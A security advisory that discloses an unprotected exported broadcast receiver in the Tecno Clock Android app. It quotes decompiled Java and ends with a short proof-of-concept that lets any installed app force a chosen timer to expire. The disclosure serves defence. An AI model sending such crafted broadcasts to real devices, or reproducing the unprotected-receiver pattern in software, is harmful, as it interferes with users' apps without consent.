**Vulnerability Title**: Tecno Clock v8.7.11.078 - Unauthorized Timer Expiration <br>
**Discovered by**: nmochea <br>
**Package Name**: com.transsion.deskclock <br>
**Affected Version**: Tecno Clock v8.7.11.078<br>

### Technical Details:
The TimerReceiver was a BroadcastReceiver that listened for the times_up broadcast action. It was exported and did not enforce any permission or origin validation, allowing any application to send a crafted broadcast. When triggered, it extracted an integer extra (timer.intent.extra) from the Intent and used it to resolve a timer instance. It then started the TimerService using an Intent constructed from this timer data. This behavior allowed a local attacker to arbitrarily expire any timer within the application without user interaction by sending a broadcast containing a chosen timer ID.

**In `TimerReceiver.onReceive()`:**
This method received a broadcast with the `times_up` action. It extracted the timer ID from the Intent extra and immediately started the `TimerService` with an Intent that processed the timer as expired. No validation of the broadcast sender was performed, no permission was required, and the timer ID was not validated.
```java
@Override
public void onReceive(Context context, Intent intent) {
    b0.c("TimerReceiver", "Received legacy timer broadcast: %s", intent.getAction());
    if ("times_up".equals(intent.getAction())) {
        context.startService(TimerService.l(context, h2.k.v().V(intent.getIntExtra("timer.intent.extra", -1))));
    }
}
```

**In `TimerService.l()`:**
This static method constructed an Intent to start TimerService with the action `com.android.deskclock.action.TIMER_EXPIRED` and included the timer ID as an extra. This method served as the entry point for forcibly expiring a timer.

```java
public static Intent l(Context context, i0 i0Var) {
    int id = i0Var == null ? -1 : i0Var.getId();
    Log.d("TimerReceiver", "createTimerExpiredIntent: ");
    return new Intent(context, (Class<?>) TimerService.class)
        .setAction("com.android.deskclock.action.TIMER_EXPIRED")
        .putExtra("com.android.deskclock.extra.TIMER_ID", id);
}
```

**In `TimerService.onStartCommand()`:**
When TimerService received the Intent with action `com.android.deskclock.action.TIMER_EXPIRED`, it processed the timer as expired, updated the state, and triggered any associated notifications or UI changes. This represented the final step in the chain, allowing a timer to end without user consent.
```java
public int onStartCommand(Intent intent, int flags, int startId) {
    ...
    if ("com.android.deskclock.action.TIMER_EXPIRED".equals(intent.getAction())) {
        // forcibly expire the timer with the given ID
        ...
    }
    ...
}
```

## Exploitation
To exploit this issue, a malicious application must be installed on the victim’s device. See the Java code below:
```java
Intent i = new Intent("times_up");
i.setComponent(new ComponentName("com.transsion.deskclock", "com.transsion.deskclock.timer.TimerReceiver"));
i.putExtra("timer.intent.extra", 0); 
sendBroadcast(i);
```
